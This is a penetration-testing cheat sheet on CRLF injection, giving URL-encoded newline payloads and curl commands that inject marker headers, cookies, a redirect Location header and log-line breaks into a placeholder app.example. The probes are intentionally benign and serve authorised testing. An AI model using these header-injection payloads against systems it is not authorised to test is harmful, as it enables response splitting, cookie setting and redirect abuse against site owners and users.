---
title: CRLF Injection
description: >-
  Encoded newline probes for reflected headers, redirect responses, cookies, and log boundaries.
icon: arrows-left-right-to-line
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# CRLF Injection

## CRLF Injection — Cheat Sheet

{% hint style="info" %}
**What is CRLF Injection?**

CRLF injection places carriage-return or line-feed characters into a value that later becomes a header or record separator. The effect depends on decoding and output handling; modern HTTP libraries often reject these characters before a response is sent.
{% endhint %}

<details open>

<summary>Header Boundary Probes</summary>

{% code title="Insert a harmless response header" overflow="wrap" %}
```text
/continue?next=%2Fdashboard%0D%0AX-Probe%3A%20crlf-marker
```
{% endcode %}

Check raw response headers for X-Probe, not a reflected string in the body.

{% code title="Send encoded bytes without normalization" overflow="wrap" %}
```bash
curl --path-as-is -i 'https://app.example/continue?next=%2Fdashboard%0D%0AX-Probe%3A%20crlf-marker'
```
{% endcode %}

Keep redirect following disabled to inspect the original response.

{% code title="Compare individual newline forms" overflow="wrap" %}
```text
%0D%0AX-Probe%3A%20crlf-marker
%0AX-Probe%3A%20crlf-marker
%0DX-Probe%3A%20crlf-marker
```
{% endcode %}

Different parsers may reject, normalize, or accept lone newline characters.

</details>

<details open>

<summary>Decoding and Response Structure</summary>

{% code title="Probe a second decoding pass" overflow="wrap" %}
```text
%250D%250AX-Probe%253A%2520crlf-marker
```
{% endcode %}

Double encoding only matters when two stages decode the value.

{% code title="Distinguish header injection from body injection" overflow="wrap" %}
```text
%0D%0A%0D%0Acrlf-body-marker
```
{% endcode %}

An empty header line ends the header section in HTTP/1.1. Verify the complete raw response structure.

{% code title="Check a marker cookie" overflow="wrap" %}
```text
%0D%0ASet-Cookie%3A%20crlf_marker%3D1%3B%20Path%3D%2F%3B%20SameSite%3DLax
```
{% endcode %}

A new Set-Cookie header shows header control. Existing session cookies need not be modified.

{% code title="Probe a redirect header" overflow="wrap" %}
```text
%0D%0ALocation%3A%20https%3A%2F%2Fother.example%2Fmarker
```
{% endcode %}

Duplicate Location headers are handled inconsistently; observe the browser destination.

</details>

<details open>

<summary>Logs and Evidence</summary>

{% code title="Compare encoded versus literal reflection" overflow="wrap" %}
```bash
curl -sS -D - 'https://app.example/search?q=probe%0D%0AX-Probe%3A%20marker'
```
{% endcode %}

Literal percent sequences or HTML-escaped output are not injected headers.

{% code title="Check a log delimiter locally" overflow="wrap" %}
```text
normal-input%0Alog-marker
```
{% endcode %}

Confirm whether the server decodes and logs a newline. A split log record is a different impact from response splitting.

{% code title="Save original headers for comparison" overflow="wrap" %}
```bash
curl -sS -D response-headers.txt -o response-body.txt 'https://app.example/continue?next=%2Fdashboard'
```
{% endcode %}

Compare a baseline and a probe using raw headers; proxy formatting can conceal the boundary.

</details>

